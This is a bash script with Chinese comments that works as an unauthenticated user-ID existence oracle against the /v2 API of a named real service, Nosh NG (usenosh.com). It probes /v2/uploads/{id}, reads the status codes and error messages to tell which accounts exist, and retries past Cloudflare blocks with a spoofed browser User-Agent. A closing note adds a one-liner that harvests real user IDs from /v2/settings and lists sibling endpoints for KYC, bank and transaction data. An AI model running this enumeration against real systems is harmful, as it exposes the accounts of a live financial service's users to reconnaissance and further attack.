#!/usr/bin/env bash
# Nosh NG (usenosh.com) /v2 未认证 userId 存在性 oracle —— 单端点版（uploads）
# 用法: bash usenosh_v2_userid_oracle.sh <api_base> <front_origin> <zero_id> [<candidate_id> ...]
# 例:   bash usenosh_v2_userid_oracle.sh https://api.usenosh.com https://usenosh.com 000000000000000000000000 65c0d2a7e550cd193b013421
#
# 判据（HTTP 状态 + body.message）:
#   400 "you have entered an invalid id"  -> 不是 24 位 ObjectId，oracle 前置基线
#   400 "no such user"                    -> 合法 id 但用户不存在
#   401 "Your session has expired..."     -> 用户存在，仅鉴权失败  <== 命中
#   403 / Cloudflare 挑战                 -> 连接被拦，不是有效态，重建连接重试

set -u
BASE="${1:?api base}"
ORIGIN="${2:?front origin}"
ZERO="${3:-000000000000000000000000}"
shift 3 || true

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
TMPD="$(mktemp -d)"; trap 'rm -rf "$TMPD"' EXIT
printf 'i2567 benign upload probe\n' > "$TMPD/probe.txt"

# 单次探测：multipart 上传到 /v2/uploads/{id}；返回 "code<TAB>message"
probe() {
  local id="$1" out
  out="$(curl -sk --noproxy '*' --http1.1 -m 25 \
      -X POST "$BASE/v2/uploads/$id" \
      -H "Origin: $ORIGIN" -H "Referer: $ORIGIN/" -H "User-Agent: $UA" \
      -H 'Accept: application/json' \
      -F "files=@$TMPD/probe.txt;type=text/plain;filename=probe.txt" \
      -w '\n__CODE__%{http_code}' 2>/dev/null)"
  local code="${out##*__CODE__}"; local body="${out%$'\n'__CODE__*}"
  local msg; msg="$(printf '%s' "$body" | sed -n 's/.*"message":"\([^"]*\)".*/\1/p')"
  printf '%s\t%s\n' "${code:-000}" "${msg:-<no-json>}"
}

# 带 403 重试（Cloudflare 间歇拦截：必须换新连接重试到非 403）
probe_retry() {
  local id="$1" i r
  for i in 1 2 3 4 5 6; do
    r="$(probe "$id")"
    case "${r%%$'\t'*}" in 403|000) sleep "$((i))"; continue;; esac
    printf '%s' "$r"; return
  done
  printf '%s\t<still blocked after retries>' "${r%%$'\t'*}"
}

classify() {
  local code="$1" msg="$2"
  case "$code:$msg" in
    400:*invalid\ id*)    echo "BASELINE_INVALID_ID" ;;
    400:*no\ such\ user*) echo "NOT_EXIST" ;;
    401:*)                echo "EXISTS(login-required)" ;;
    403:*)                echo "BLOCKED_CF" ;;
    *)                    echo "UNKNOWN" ;;
  esac
}

echo "== 0) 全零基线（不做这步就会误判） =="
r="$(probe_retry "$ZERO")"; echo "  $ZERO  -> HTTP ${r%%$'\t'*}  ${r#*$'\t'}  [$(classify "${r%%$'\t'*}" "${r#*$'\t'}")]"

if [ "$#" -gt 0 ]; then
  echo "== 1) 逐条判定候选 id =="
  for id in "$@"; do
    r="$(probe_retry "$id")"
    printf '  %-26s -> HTTP %-3s %-40s [%s]\n' "$id" "${r%%$'\t'*}" "${r#*$'\t'}" "$(classify "${r%%$'\t'*}" "${r#*$'\t'}")"
    sleep 2
  done
fi

cat <<'NOTE'
== 2) 真实 userId 采集（匿名，用来喂上面的 oracle） ==
curl -sk --noproxy '*' "https://api.<主域>/v2/settings" -H "Origin: https://<主域>" \
  | grep -oE 'https://assets\.<主域>/[0-9a-f]{24}/' | sed -E 's#.*/([0-9a-f]{24})/#\1#' | sort -u

== 同类端点（同一缺陷面，可交叉确认） ==
POST  /v2/uploads/<id>                     # 本脚本
GET   /v2/users/user/<id>                  # 400 invalid id / 400 no such user / 401 unauthenticated
PATCH /v2/auth/privileges/<id>             # 401(存在) vs 400 no such user
      /v2/kyc/user/<id>、/v2/vba/vbas/user/<id>、/v2/banks/user/<id>
      /v2/transactions/user/<id>、/v2/notifications/user/<id>
      /v2/refills/user/<id>、/v2/ghs/user/<id>、/v2/gcp/purchases/user/<id>

== 对照（证明是顺序问题而非全局无鉴权） ==
GET  /v2/users/stats      -> 401 unauthenticated   # 鉴权早于业务
POST /v2/trades/user/5    -> 401 unauthenticated   # 鉴权早于参数校验
NOTE